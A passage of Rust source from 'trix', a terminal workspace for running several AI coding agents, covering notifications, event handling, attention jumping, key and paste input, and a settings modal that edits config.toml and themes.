        while self.notices.len() > MAX_NOTICES {
            self.notices.remove(0).1.withdraw();
        }
    }

    /// Stop waiting for clicks on the notifications whose agent `which`
    /// picks, and forget those already clicked or closed.
    fn withdraw_notices(&mut self, which: impl Fn(About) -> bool) {
        self.notices.retain(|(about, n)| {
            if which(*about) {
                n.withdraw();
            }
            n.waiting()
        });
    }

    /// The agent at `idx` has been seen: it's no longer news, and its
    /// notifications have nothing left to show. Every way an agent gets
    /// seen goes through here.
    fn mark_seen(&mut self, idx: usize) {
        let Some(a) = self.agents.get_mut(idx) else { return };
        a.unseen = false;
        let id = a.id;
        self.withdraw_notices(|x| x == About::Agent(id));
    }

    /// Stop waiting for every click: the workspace is going away.
    pub fn withdraw_all_notices(&mut self) {
        self.withdraw_notices(|_| true);
    }

    /// A notification was clicked: show the agent it was about, and bring
    /// the terminal trix is attached in to the front, on its workspace.
    /// Detached, the agent is still the one the next attach shows.
    fn notify_clicked(&mut self, id: Option<u32>) {
        if let Some(i) = id.and_then(|id| self.index_of(id)) {
            self.close_view_modal();
            self.set_focus(i);
        }
        if let Some(pid) = self.client_pid {
            let own = crate::platform::OwnTitle { exact: self.last_title.clone(), session: (!crate::session::is_default()).then(|| crate::session::name().to_string()) };
            let _ = std::thread::Builder::new().name("trix-raise".into()).spawn(move || crate::platform::raise_window(pid, &own));
        }
    }

    /// Close a modal that only shows something, so the agent a click went to
    /// isn't hidden behind it. One you're typing into or answering stays,
    /// and so does a review with notes not sent yet, or a git step under way.
    fn close_view_modal(&mut self) {
        let close = match &self.modal {
            Some(Modal::Help | Modal::Guide(_) | Modal::Spend(_) | Modal::Menu(_) | Modal::Search(_) | Modal::Settings(_)) => true,
            Some(Modal::Missions(p)) => p.browsing(),
            Some(Modal::Review(r)) => r.notes.is_empty() && r.busy.is_none() && matches!(r.mode, crate::review::Mode::Browse),
            _ => false,
        };
        if !close {
            return;
        }
        if matches!(self.modal, Some(Modal::Settings(_))) {
            self.untry_theme();
        }
        self.modal = None;
        self.dirty = true;
    }

    /// Jump to the agent that most needs the human: blocked first, then
    /// unseen finished work, oldest first.
    pub fn next_attention(&mut self) {
        let mut best: Option<(u8, Instant, usize)> = None;
        for (i, a) in self.agents.iter().enumerate() {
            if i == self.focus && !a.unseen {
                continue;
            }
            let rank = match a.state {
                State::Blocked => 0,
                State::Done if a.unseen => 1,
                State::Exited if a.unseen => 2,
                _ => continue,
            };
            let cand = (rank, a.state_since, i);
            if best.is_none_or(|b| (cand.0, cand.1) < (b.0, b.1)) {
                best = Some(cand);
            }
        }
        match best {
            Some((_, _, i)) => self.set_focus(i),
            None => self.toast("all clear — nobody needs you", ToastKind::Good),
        }
    }

    // ───────────────────────────── events ─────────────────────────────

    pub fn handle(&mut self, ev: AppEvent) {
        match ev {
            AppEvent::Key(k) => {
                if k.kind != KeyEventKind::Release {
                    self.on_key(k);
                }
            }
            AppEvent::Mouse(m) => self.on_mouse(m),
            AppEvent::Paste(s) => self.on_paste(s),
            AppEvent::Resize => {
                // Input can arrive in the same batch, before the next draw.
                self.hits = HitMap::default();
                if matches!(self.modal, Some(Modal::Missions(_) | Modal::New(_) | Modal::TrustSetup(_))) {
                    self.dialog_hidden.set(true);
                }
                self.resize_pending = false;
                self.dirty = true;
            }
            AppEvent::SearchReady(token, hits, agents, capped) => {
                let Some(Modal::Search(s)) = &mut self.modal else { return };
                if !s.pending.as_ref().is_some_and(|p| token.ptr_eq(&Arc::downgrade(p))) {
                    return;
                }
                s.pending = None;
                s.hits = hits;
                s.agents = agents;
                s.capped = capped;
                self.dirty = true;
                if std::mem::take(&mut s.jump_pending) {
                    self.modal_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
                }
            }
            AppEvent::FocusGained => {
                self.term_focused = true;
                self.mark_seen(self.focus);
                self.dirty = true;
            }
            AppEvent::FocusLost => self.term_focused = false,
            AppEvent::NotifyClicked(id) => self.notify_clicked(id),
            AppEvent::Output(id) => {
                if let Some(i) = self.index_of(id) {
                    self.agents[i].on_output();
                    // Only redraw for output we can actually see: the grid
                    // shows one page of agents, not all of them.
                    let seen = if self.view == View::Grid {
                        matches!((self.grid_slot(i), self.grid_slot(self.focus)), (Some(i), Some(f)) if crate::ui::on_grid_page(i, f))
                    } else {
                        i == self.focus
                    };
                    if seen {
                        self.dirty = true;
                    }
                }
            }
            AppEvent::PtyWrite(id, s) => {
                if let Some(i) = self.index_of(id) {
                    self.agents[i].write(s.into_bytes());
                }
            }
            AppEvent::PtyWriteFn(id, f) => {
                if let Some(i) = self.index_of(id) {
                    let (c, l) = self.agents[i].size;
                    let ws = WindowSize { num_cols: c, num_lines: l, cell_width: 9, cell_height: 18 };
                    self.agents[i].write(f(ws).into_bytes());
                }
            }
            AppEvent::ColorRequest(id, index, f) => {
                if let Some(i) = self.index_of(id)
                    && let Some(c) = self.pane_color(i, index)
                {
                    self.agents[i].write(f(c).into_bytes());
                }
            }
            AppEvent::Title(id, t) => {
                if let Some(i) = self.index_of(id) {
                    self.agents[i].on_title(t);
                    self.dirty = true;
                }
            }
            AppEvent::Bell(id) => {
                if let Some(i) = self.index_of(id)
                    && (i != self.focus || !self.term_focused)
                {
                    self.agents[i].unseen = true;
                    self.dirty = true;
                }
            }
            AppEvent::Exit(id, code) => {
                if let Some(i) = self.index_of(id) {
                    let focused = i == self.focus && self.term_focused;
                    let a = &mut self.agents[i];
                    a.exit_code = code;
                    a.activity = match code {
                        Some(0) | None => "exited".into(),
                        Some(c) => format!("exited with code {c}"),
                    };
                    a.set_state(State::Exited, focused);
                    a.unseen = !focused;
                    if self.parked.contains(&id) {
                        // Not news: it was restored stopped on purpose.
                        a.activity = "restored · enter to start".into();
                        a.unseen = false;
                    }
                    self.dirty = true;
                }
            }
            // A program in a pane asked to set the clipboard: pass the request
            // on and let the user's terminal decide, as it would without trix.
            // Never straight to pbcopy / wl-copy: that would skip its policy.
            AppEvent::Clipboard(s) => send_osc52(&self.out, &s),
            AppEvent::Hook(msg) => {
                if let Some(i) = self.index_of(msg.agent) {
                    let focused = i == self.focus && self.term_focused;
                    if let Some(prev) = self.agents[i].on_hook(&msg, focused) {
                        self.transitioned(i, prev);
                    }
                    // Needing you may have moved it up the list.
                    let i = self.index_of(msg.agent).unwrap_or(i);
                    // A finished turn through `notify` but never a lifecycle
                    // hook: Codex has them, they just aren't trusted yet.
                    if msg.event == "agent-turn-complete" && !self.agents[i].hooked && !self.codex_hint {
                        self.codex_hint = true;
                        self.toast("for live Codex detail, trust trix's hooks once in Codex: /hooks", ToastKind::Info);
                    }
                    self.dirty = true;
                }
            }
            AppEvent::Session(_) => {}
            AppEvent::Context(id, ctx) => {
                if let Some(i) = self.index_of(id) {
                    self.agents[i].context = ctx;
                    self.dirty = true;
                }
            }
            AppEvent::Month(ym, month) => {
                // A new month starts its budget over.
                if ym != self.month.0 {
                    self.month_level = 0;
                    // If the Spend modal was viewing the month that just ended,
                    // freeze its data on the modal so it keeps showing it.
                    let prev_ym = self.month.0;
                    let prev_month = std::mem::take(&mut self.month.1);
                    if let Some(Modal::Spend(s)) = &mut self.modal
                        && s.ym == prev_ym
                        && s.month.is_none()
                    {
                        s.month = Some(prev_month);
                    }
                }
                self.month = (ym, month);
                let _ = self.check_budgets();
                self.dirty = true;
            }
            AppEvent::Prices(feed) => {
                self.price_feed = feed;
                let _ = self.check_budgets();
                self.dirty = true;
            }
            AppEvent::Update(feed) => {
                self.update_feed = feed;
                self.dirty = true;
            }
            AppEvent::Spend(id, spend) => {
                if let Some(i) = self.index_of(id) {
                    let a = &mut self.agents[i];
                    a.spend = if a.inherited.is_empty() { spend } else { crate::usage::less(&spend, &a.inherited) };
                    let _ = self.check_budgets();
                    self.drive_missions();
                    self.dirty = true;
                }
            }
            AppEvent::Git(id, branch, diff) => {
                if let Some(i) = self.index_of(id) {
                    self.agents[i].branch = branch;
                    self.agents[i].diff = diff;
                    self.dirty = true;
                }
            }
            AppEvent::Review(id, op, outcome) => self.review_done(id, op, outcome),
            AppEvent::Offer(token, found) => self.on_offer(token, found),
            AppEvent::Kept(found) => self.on_kept(found),
            AppEvent::DeleteChecked(plan, result) => {
                // Esc, detach or a newer confirmation supersedes this check.
                if matches!(&self.modal, Some(Modal::CheckingDelete(current)) if Arc::ptr_eq(current, &plan)) {
                    self.modal = None;
                    match result {
                        Ok(guard) => self.delete_self = Some((plan, guard)),
                        Err(e) => self.toast(e, ToastKind::Bad),
                    }
                }
            }
            AppEvent::MissionChecked(done) => self.mission_checked(*done),
            AppEvent::PreviewReady => self.dirty = true,
            AppEvent::CheckoutReady(done) => self.checkout_done(*done),
            AppEvent::Cleaned(done) => self.on_cleaned(done),
            AppEvent::ProjectDeleted(result) => match result {
                Ok(report) => self.toast(report.message, if report.kept { ToastKind::Info } else { ToastKind::Good }),
                Err(e) => self.toast(e, ToastKind::Bad),
            },
        }
    }

    /// Timer: heuristics, theme reload, toast expiry, terminal title.
    pub fn tick(&mut self) {
        for i in 0..self.agents.len() {
            let focused = i == self.focus && self.term_focused;
            if let Some(prev) = self.agents[i].heuristics(focused) {
                self.transitioned(i, prev);
                self.dirty = true;
            }
        }
        if self.toast.as_ref().is_some_and(|t| t.at.elapsed() > Duration::from_secs(4)) {
            self.toast = None;
            self.dirty = true;
        }
        self.update_title();
    }

    pub fn slow_tick(&mut self) {
        self.drive_missions();
        // An agent at work is something going on, however long it takes.
        if self.agents.iter().any(|a| a.state == State::Working) {
            self.clock.active(std::time::SystemTime::now());
        }
        let trying = matches!(&self.modal, Some(Modal::Settings(Settings { picker: Some(_), .. })));
        if let Some((t, source)) = self.theme_watch.poll() {
            if trying {
                // Changed while one is tried on: what to go back to.
                self.theme_preview = Some((t, source));
            } else {
                self.theme = t;
                self.theme_source = source;
                self.sync_agent_themes();
                self.dirty = true;
            }
        }
        // The theme list went some way other than its own keys.
        if !trying {
            self.untry_theme();
        }
        self.sync_git_targets();
        self.persist();
        self.sync_holders();
        self.reload_config();
        // The clock and the timers: redraw when what they show changed.
        let shown = crate::ui::times_shown(self);
        if shown != self.times_shown {
            self.times_shown = shown;
            self.dirty = true;
        }
    }

    /// Agent `i` has just come to need you (`State::Blocked`): it goes to the
    /// top of the list, the first place after the pinned agents, as
    /// `toggle_pin` moves one. A pinned one stays where it is. It stays where
    /// it went once answered. Everything else that holds an agent keeps it by
    /// id; the focus is an index, so it's set again to the same agent, never
    /// through `set_focus`: typing goes on into the agent it went into, which
    /// isn't marked seen by this. Where agent `i` is now.
    fn needs_you_to_top(&mut self, i: usize) -> usize {
        let pinned = self.agents.iter().filter(|a| a.pinned).count();
        if self.agents[i].pinned || i <= pinned {
            return i;
        }
        let focused = self.agents.get(self.focus).map(|a| a.id);
        let a = self.agents.remove(i);
        self.agents.insert(pinned, a);
        if let Some(f) = focused.and_then(|f| self.index_of(f)) {
            self.focus = f;
        }
        self.dirty = true;
        pinned
    }

    fn transitioned(&mut self, i: usize, prev: State) {
        // Only needing you to go on moves an agent: not finishing, being
        // unseen or over a budget. Staying blocked doesn't move it again.
        let i = if self.agents[i].state == State::Blocked && prev != State::Blocked { self.needs_you_to_top(i) } else { i };
        let num = self.agent_number(i);
        let a = &self.agents[i];
        let looking = i == self.focus && self.term_focused;
        let needs_you = a.state == State::Blocked;
        let (title, body, urgent) = match a.state {
            State::Blocked => (format!("{} needs you", a.name), a.activity.clone(), true),
            State::Done if prev == State::Working => {
                (format!("{} finished", a.name), a.activity.clone(), false)
            }
            _ => return,
        };
        if looking {
            return;
        }
        let title = if crate::session::is_default() { title } else { format!("{title} · {}", crate::session::name()) };
        let n = &self.config.notify;
        let wanted = if needs_you { n.needs_you } else { n.done };
        let id = a.id;
        let notice = (wanted && n.desktop).then(|| desktop_notify(&title, &body, urgent, self.on_click(Some(id)))).flatten();
        let command = n.command.clone().filter(|_| wanted);
        let bell = wanted && n.bell && !self.term_focused;
        let sound = &self.config.sound;
        let tone = if needs_you { sound.needs_you.clone() } else { sound.done.clone() };
        let tone = tone.filter_muted(sound.muted(a.kind.label(), &a.name));
        let event = command.as_ref().map(|_| crate::events::agent_event("state", a, num, Some(prev)).to_string());
        let agent = a.name.clone();

        if let (Some(argv), Some(event)) = (command, event) {
            let env = [
                ("TRIX_NOTIFY_EVENT", if needs_you { "needs-you" } else { "done" }.to_string()),
                ("TRIX_NOTIFY_AGENT", agent),
                ("TRIX_NOTIFY_TITLE", title),
                ("TRIX_NOTIFY_BODY", body),
                ("TRIX_NOTIFY_SESSION", crate::session::name().to_string()),
            ];
            if let Err(e) = crate::platform::run(&argv, &env, event.into_bytes()) {
                self.toast(format!("notify.command {}: {e}", argv[0]), ToastKind::Bad);
            }
        }
        if tone != crate::config::Tone::Off && std::env::var_os("TRIX_NO_SOUND").is_none() {
            // A burst of them makes one sound, needs-you and done apart.
            let last = if needs_you { &mut self.last_needs_you_sound } else { &mut self.last_completion_sound };
            let now = Instant::now();
            if completion_sound_due(*last, now) {
                *last = Some(now);
                play_sound(&tone);
            }
        }
        if bell {
            // Bell → compositor urgency hint on the terminal window.
            self.out.send_all(b"\x07");
        }
        self.keep_notice(About::Agent(id), notice);
    }

    fn update_title(&mut self) {
        let blocked = self.agents.iter().filter(|a| a.state == State::Blocked).count();
        let working = self.agents.iter().filter(|a| a.state == State::Working).count();
        let base = if crate::session::is_default() { "trix".to_string() } else { format!("trix · {}", crate::session::name()) };
        let title = match (blocked, working) {
            (0, 0) => base,
            (0, w) => format!("{base} · {w} working"),
            (b, _) => format!("{base} · {b} need{} you", if b == 1 { "s" } else { "" }),
        };
        if title != self.last_title {
            self.out.send_all(format!("\x1b]0;{title}\x07").as_bytes());
            self.last_title = title;
        }
    }

    /// What a key does, or a hint in the bottom bar clicked; `n` is which
    /// agent `jump` goes to (0-based).
    fn run(&mut self, action: Action, n: usize) {
        match action {
            Action::New => self.open_new(),
            Action::Missions => self.open_missions(),
            Action::Projects => {
                let mut items = crate::project::list();
                items.insert(0, (crate::session::DEFAULT.into(), PathBuf::new()));
                let sel = items.iter().position(|(name, _)| name == crate::session::name()).unwrap_or(0);
                // Snapshot counts once, without contacting other session servers.
                let items = items.into_iter().map(|(name, path)| {
                    let saved = if name == crate::session::name() { None } else { state::saved_count(&name) };
                    (name, path, saved)
                }).collect();
                self.modal = Some(Modal::Projects { items, sel });
            }
            Action::Jump => self.focus_number(n + 1),
            Action::Next | Action::Prev => self.step_focus(action == Action::Next),
            Action::Attention => self.next_attention(),
            Action::Grid => {
                self.view = if self.view == View::Grid { View::Focus } else { View::Grid };
                self.keep_grid_focus();
            }
            Action::Sidebar => self.sidebar = !self.sidebar,
            // wide → narrow → icons → wide, from what's on screen. From
            // hidden, it brings the sidebar back small, as narrow as it was.
            Action::MiniSidebar => {
                if !self.sidebar || self.sidebar_room == 0 {
                    let size = if self.sidebar { self.sidebar_size().cycle(true) } else { self.sidebar_size().max(SidebarSize::Narrow) };
                    self.set_sidebar_size(size);
                } else {
                    // A narrow window draws a smaller size than the one
                    // chosen, so cycle from the one drawn, to the next
                    // choice that draws something else.
                    let from = self.sidebar_drawn;
                    let (room, grid) = (self.sidebar_room, self.grid_split());
                    let mut size = from.unwrap_or(self.sidebar_size());
                    let next = (0..3).find_map(|_| {
                        size = size.cycle(true);
                        (crate::ui::sidebar_fit(size, room, grid) != from).then_some(size)
                    });
                    match next {
                        Some(size) => self.set_sidebar_size(size),
                        None => self.toast("sidebar: no room for another size in a window this narrow", ToastKind::Info),
                    }
                }
            }
            Action::Compact => {
                let on = !self.sidebar_compact;
                self.toast(if on { "sidebar: compact cards" } else { "sidebar: full cards, scrolling" }, ToastKind::Info);
                self.set_sidebar_compact(on);
            }
            Action::Search => {
                if self.agents.is_empty() {
                    self.toast("no agents to search yet", ToastKind::Info);
                } else {
                    self.search_due = None;
                    self.modal = Some(Modal::Search(Search::default()));
                }
            }
            Action::Broadcast => {
                if self.agents.is_empty() {
                    self.toast("no agents to talk to yet", ToastKind::Info);
                } else {
                    let target = if self.selected.is_empty() { BroadcastTarget::All } else { BroadcastTarget::Selected };
                    self.modal = Some(Modal::Broadcast(TextInput::default(), target));
                }
            }
            Action::Rename => {
                if let Some(id) = self.focused().map(|a| a.id) {
                    self.start_rename(id);
                }
            }
            Action::Review => match self.focused().map(|a| a.id) {
                Some(id) => self.open_review(id),
                None => self.toast("no agent to review yet", ToastKind::Info),
            },
            Action::Clone => match self.focused().map(|a| a.id) {
                Some(id) => self.clone_agent(id),
                None => self.toast("no agent to clone yet", ToastKind::Info),
            },
            Action::Close => {
                if !self.selected.is_empty() {
                    self.ask_close_selected();
                } else if let Some(id) = self.focused().map(|a| a.id) {
                    self.ask_close(id);
                }
            }
            Action::Menu => self.open_focused_menu(),
            Action::Select => {
                if let Some(id) = self.focused().map(|a| a.id) {
                    self.toggle_selected(id);
                }
            }
            Action::Detach => self.detach = true,
            Action::Help => self.modal = Some(Modal::Help),
            Action::Spend => {
                let now = crate::ledger::Ym::now();
                self.modal = Some(Modal::Spend(SpendModal::open(now, now)));
            }
            Action::Settings => self.open_settings(),
            Action::Quit => {
                if self.agents.iter().any(|a| a.state != State::Exited) {
                    self.modal = Some(Modal::ConfirmQuit(0));
                } else {
                    self.quit = true;
                }
            }
        }
    }

    /// Two or more panes side by side in the grid, which the sidebar
    /// steps aside for rather than narrow.
    pub fn grid_split(&self) -> bool {
        self.view == View::Grid && self.grid_shown().len() > 1
    }

    pub fn sidebar_size(&self) -> SidebarSize {
        match (self.sidebar_mini, self.sidebar_icons) {
            (false, _) => SidebarSize::Wide,
            (true, false) => SidebarSize::Narrow,
            (true, true) => SidebarSize::Icons,
        }
    }

    /// alt+j / alt+k: the next or previous agent; in a grid of the
    /// selection, the next or previous one in it.
    fn step_focus(&mut self, forward: bool) {
        let order = if self.view == View::Grid { self.grid_shown() } else { (0..self.agents.len()).collect() };
        if order.is_empty() {
            return;
        }
        let n = order.len();
        let next = match order.iter().position(|&i| i == self.focus) {
            Some(p) if forward => order[(p + 1) % n],
            Some(p) => order[(p + n - 1) % n],
            None => order[0],
        };
        self.set_focus(next);
    }

    /// alt+m, or the settings: the sidebar's width, remembered.
    fn set_sidebar_size(&mut self, size: SidebarSize) {
        self.sidebar_mini = size != SidebarSize::Wide;
        self.sidebar_icons = size == SidebarSize::Icons;
        self.sidebar = true;
        let (mini, icons) = (self.sidebar_mini, self.sidebar_icons);
        if let Err(e) = state::update_prefs(|prefs| {
            prefs.sidebar_mini = mini;
            prefs.sidebar_icons = icons;
        }) {
            self.toast(format!("couldn't remember the sidebar size: {e}"), ToastKind::Bad);
        }
    }

    /// alt+c, or the settings: one-line cards, remembered.
    fn set_sidebar_compact(&mut self, on: bool) {
        self.sidebar_compact = on;
        self.sidebar = true;
        if let Err(e) = state::update_prefs(|prefs| {
            prefs.sidebar_compact = on;
        }) {
            self.toast(format!("couldn't remember that: {e}"), ToastKind::Bad);
        }
    }

    fn on_key(&mut self, k: KeyEvent) {
        if self.modal.is_some() {
            self.dirty = true;
            self.modal_key(k);
            return;
        }
        if let Some((action, n)) = self.config.keys.lookup(&k) {
            self.dirty = true;
            self.run(action, n);
            return;
        }

        let Some(a) = self.agents.get_mut(self.focus) else {
            if k.code == KeyCode::Enter || k.code == KeyCode::Char('n') {
                self.dirty = true;
                self.open_new();
            }
            return;
        };

        // Scrollback.
        if k.modifiers.contains(KeyModifiers::SHIFT) && matches!(k.code, KeyCode::PageUp | KeyCode::PageDown) {
            let mut t = a.term.lock();
            if !t.mode().contains(TermMode::ALT_SCREEN) {
                t.scroll_display(if k.code == KeyCode::PageUp { Scroll::PageUp } else { Scroll::PageDown });
                self.dirty = true;
                return;
            }
        }

        if a.state == State::Exited {
            if k.code == KeyCode::Enter {
                self.dirty = true;
                let i = self.focus;
                self.restart(i);
            }
            return;
        }

        if a.state == State::Blocked && matches!(k.code, KeyCode::Esc | KeyCode::Enter) {
            a.dismissed_at = Some(Instant::now());
        }
        let bytes = {
            let mut t = a.term.lock();
            // An unchanged frame here makes the echo wait for the next one.
            // Only leaving scrollback or clearing a selection needs a paint
            // before the agent's Output event (it may never echo this key).
            if t.grid().display_offset() != 0 || t.selection.is_some() {
                t.scroll_display(Scroll::Bottom);
                t.selection = None;
                self.dirty = true;
            }
            input::encode_key(&k, *t.mode())
        };
        a.user_input(bytes);
        self.clock.active(std::time::SystemTime::now());
    }

    fn on_paste(&mut self, s: String) {
        if crate::ui::resize_needed(self).is_some() {
            return;
        }
        if let Some(m) = &mut self.modal {
            match m {
                Modal::New(f) => {
                    let first = s.lines().next().unwrap_or("");
                    match f.field {
                        1 => {
                            f.dir.insert(first);
                            self.folder_edited();
                        }
                        2 => {
                            f.name.insert(first);
                            f.name_touched = true;
                        }
                        3 => f.prompt.insert(&s.replace('\n', " ")),
                        5 => f.args.insert(first),
                        _ => {}
                    }
                }
                Modal::Missions(panel) => panel.paste(&s),
                Modal::DeleteProject { input, .. } => input.insert(s.lines().next().unwrap_or("")),
                Modal::NewProject { fields, field, .. } => fields[*field].insert(s.lines().next().unwrap_or("")),
                Modal::Broadcast(t, _) | Modal::Rename(_, t) => t.insert(&s.replace('\n', " ")),
                Modal::Review(r) => {
                    use crate::review::Mode;
                    if let Mode::Note(t) | Mode::Commit(t) = &mut r.mode {
                        t.insert(&s.replace("\r\n", "\n").replace(['\r', '\n'], " "));
                    }
                }
                Modal::Search(q) => {
                    q.input.insert(s.lines().next().unwrap_or(""));
                    self.search_changed();
                }
                _ => {}
            }
            self.dirty = true;
            return;
        }
        if let Some(a) = self.agents.get_mut(self.focus) {
            let bytes = input::encode_paste(&s, *a.term.lock().mode());
            a.user_input(bytes);
            self.clock.active(std::time::SystemTime::now());
        }
    }

    // ───────────────────────────── settings ─────────────────────────────

    pub fn open_settings(&mut self) {
        let file = |t: &crate::config::Tone| match t {
            crate::config::Tone::File(p) => Some(p.clone()),
            _ => None,
        };
        let files = [file(&self.config.sound.needs_you), file(&self.config.sound.done)];
        let strip = self.config.strip.color;
        self.modal = Some(Modal::Settings(Settings { sel: Row::Theme, theme: self.theme_name(), files, strip, picker: None }));
        self.dirty = true;
    }

    fn close_settings(&mut self) {
        self.modal = None;
        self.untry_theme();
        self.dirty = true;
    }

    /// The theme in use, by name.
    fn theme_name(&self) -> String {
        if let Some(p) = self.theme_override() {
            return format!("$TRIX_THEME ({})", tilde(p));
        }
        let (choices, current) = crate::theme::choices_here(&self.theme_path);
        choices.into_iter().nth(current).map(|c| c.name).unwrap_or_default()
    }

    /// `$TRIX_THEME`'s file, when it's the theme in use: one the settings
    /// can't change.
    pub fn theme_override(&self) -> Option<&Path> {
        match &self.theme_source {
            ThemeSource::File(p) if *p != self.theme_path => Some(p),
            _ => None,
        }
    }

    /// Change a setting to the next value along, or with `forward` false
    /// the one before. The theme opens its list instead.
    fn change_setting(&mut self, row: Row, forward: bool) {
        use crate::config::{Builtin, Tone};
        let n = self.config.notify.clone();
        match row {
            Row::Theme => self.open_picker(),
            Row::ThemePanes => {
                let on = !self.config.theme.panes;
                self.set_config("theme", "panes", on.into(), on);
            }
            Row::Strip => {
                use crate::config::Paint;
                let Some(Modal::Settings(s)) = &self.modal else { return };
                let red = Some(Paint::Theme("red"));
                let next = crate::settings::cycle(&crate::settings::strip_colors(s.strip), &self.config.strip.color.or(red), forward);
                self.set_config("strip", "color", crate::settings::paint_text(next).into(), next == red);
            }
            Row::NewAgent => {
                let next = crate::settings::cycle(&crate::settings::start_as(), &self.config.new.agent, forward);
                self.set_config("new", "agent", crate::settings::start_as_text(next).into(), next == Some(Kind::Claude));
            }
            Row::NewWorktree => {
                let on = !self.config.new.worktree;
                self.set_config("new", "worktree", on.into(), !on);
            }
            Row::Restore => {
                use crate::config::Restore;
                let next = crate::settings::cycle(&Restore::ALL, &self.config.workspace.restore, forward);
                self.set_config("workspace", "restore", next.name().into(), next == Restore::Ask);
            }
            Row::CheckUpdates => {
                let on = !self.config.workspace.check_updates;
                self.set_config("workspace", "check_updates", on.into(), on);
            }
            Row::SidebarMini => self.set_sidebar_size(self.sidebar_size().cycle(forward)),
            Row::SidebarCompact => self.set_sidebar_compact(!self.sidebar_compact),
            Row::NerdFont => {
                let on = !self.config.ui.nerd_font;
                self.set_config("ui", "nerd_font", on.into(), !on);
            }
            Row::NotifyNeedsYou | Row::NotifyDone => {
                let (needs_you, done) = if row == Row::NotifyNeedsYou { (!n.needs_you, n.done) } else { (n.needs_you, !n.done) };
                let on: toml_edit::Array = [needs_you.then_some("needs-you"), done.then_some("done")].into_iter().flatten().collect();
                self.set_config("notify", "on", on.into(), needs_you && done);
            }
            Row::Desktop => {
                self.set_config("notify", "desktop", (!n.desktop).into(), !n.desktop);
            }
            Row::Bell => {
                self.set_config("notify", "bell", (!n.bell).into(), !n.bell);
            }
            Row::SoundNeedsYou | Row::SoundDone => {
                let Some(Modal::Settings(s)) = &self.modal else { return };
                let needs_you = row == Row::SoundNeedsYou;
                let (now, file) = if needs_you { (&self.config.sound.needs_you, &s.files[0]) } else { (&self.config.sound.done, &s.files[1]) };
                let next = crate::settings::next_tone(now, file.as_deref(), forward);
                let (key, default) = if needs_you { ("needs_you", Tone::Off) } else { ("done", Tone::Builtin(Builtin::Chime)) };
                let text = crate::settings::tone_text(&next);
                // Hear what it is now.
                if self.set_config("sound", key, text.into(), next == default) && !cfg!(test) && std::env::var_os("TRIX_NO_SOUND").is_none() {
                    play_sound(&next);
                }
            }
        }
        self.dirty = true;
    }

    /// Set `[table] key` in `config.toml`, keeping the rest of the file as
    /// written (see `settings::edit`), and use it now. `false`, with a
    /// toast saying why, when it can't: the file has a mistake to fix
    /// first, or can't be written.
    fn set_config(&mut self, table: &str, key: &str, value: toml_edit::Value, default: bool) -> bool {
        let path = self.config_path.clone();
        let text = match std::fs::read_to_string(&path) {
            Ok(t) => t,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => String::new(),
            Err(e) => {
                self.toast(format!("couldn't read {}: {e}", tilde(&path)), ToastKind::Bad);
                return false;
            }
        };
        let dir = path.parent().unwrap_or(Path::new("/"));
        let edited = crate::settings::edit(&text, table, key, value, default).and_then(|new| crate::config::parse(&new, dir).map(|c| (new, c)));
        let (new, config) = match edited {
            Ok(x) => x,
            Err(e) => {
                self.toast(format!("{}: {e} — fix that first (`trix config` checks it)", tilde(&path)), ToastKind::Bad);
                return false;
            }
        };
        if new != text
            && let Err(e) = state::write_through(&path, new.as_bytes())
        {
            self.toast(format!("couldn't write {}: {e}", tilde(&path)), ToastKind::Bad);
            return false;
        }
        // In use now; reading it back a second later finds nothing new.
        self.config = config;
        self.config_failed = false;
        self.config_stamp = crate::config::stamp_of(&path);
        self.sync_agent_themes();
        true
    }

    fn open_picker(&mut self) {
        if let Some(p) = self.theme_override() {
            let p = tilde(p);
            self.toast(format!("TRIX_THEME is set, so trix uses {p}: unset it to pick a theme here"), ToastKind::Info);
            return;
        }
        let (choices, current) = crate::theme::choices_here(&self.theme_path);
        if let Some(Modal::Settings(s)) = &mut self.modal {
            s.picker = Some(Picker { choices, sel: current, current });
            self.theme_preview = Some((self.theme.clone(), self.theme_source.clone()));
        }
    }

    /// Show theme `sel` of the list, without keeping it yet.
    fn try_theme(&mut self, sel: usize) {
        let Some(Modal::Settings(Settings { picker: Some(p), .. })) = &mut self.modal else { return };
        let Some(c) = p.choices.get(sel) else { return };
        p.sel = sel;
        self.theme = c.look.clone();
        self.theme_source = c.source.clone();
        self.dirty = true;
    }

    /// Back to the theme there was before trying any on.
    fn untry_theme(&mut self) {
        if let Some((t, source)) = self.theme_preview.take() {
            self.theme = t;
            self.theme_source = source;
            self.sync_agent_themes();
            self.dirty = true;
        }
    }

    /// Keep the theme tried on: trix's own `colors.toml` becomes it.
    fn keep_theme(&mut self) {
        let Some(Modal::Settings(s)) = &mut self.modal else { return };
        let Some(p) = s.picker.take() else { return };
        let choice = p.choices[p.sel].clone();
        match crate::theme::install(&choice, &self.theme_path, &p.choices) {
            Ok(backup) => {
                s.theme = choice.name.clone();
                self.theme_preview = None;
                // It's showing already; the watcher sees the file now, not
                // a second later, and has the final word on where it's from.
                if let Some((t, source)) = self.theme_watch.poll() {
                    self.theme = t;
                    self.theme_source = source;
                }
                self.sync_agent_themes();
                let text = match backup {
                    Some(b) => format!("theme: {} · your colors.toml is now {}", choice.name, tilde(&b)),
                    None => format!("theme: {}", choice.name),
                };
                self.toast(text, ToastKind::Good);
            }
            Err(e) => {
                let text = format!("couldn't write {}: {e}", tilde(&self.theme_path));
                self.toast(text, ToastKind::Bad);
                self.untry_theme();
            }
        }
        self.dirty = true;
    }

    fn settings_key(&mut self, k: KeyEvent) {
        let Some(Modal::Settings(s)) = &mut self.modal else { return };
        // Letters only as themselves: ctrl+c is "go away".
        let plain = !k.modifiers.intersects(KeyModifiers::CONTROL | KeyModifiers::ALT);
        let ctrl = k.modifiers.contains(KeyModifiers::CONTROL);
        let away = k.code == KeyCode::Esc || (ctrl && matches!(k.code, KeyCode::Char('c' | 'g')));
        // The settings key closes them from anywhere in them.
        if self.config.keys.lookup(&k).is_some_and(|(a, _)| a == Action::Settings) {
            self.close_settings();
            return;
        }
        let up = matches!(k.code, KeyCode::Up | KeyCode::BackTab) || (plain && k.code == KeyCode::Char('k'));
        let down = matches!(k.code, KeyCode::Down | KeyCode::Tab) || (plain && k.code == KeyCode::Char('j'));
        let left = plain && matches!(k.code, KeyCode::Left | KeyCode::Char('h'));
        let go = plain && matches!(k.code, KeyCode::Enter | KeyCode::Right | KeyCode::Char(' ' | 'l'));
        if let Some(p) = &s.picker {
            let (sel, last) = (p.sel, p.choices.len().saturating_sub(1));
            if away || left {
                s.picker = None;
                self.untry_theme();
            } else if go {
                self.keep_theme();
            } else {
                let to = match k.code {
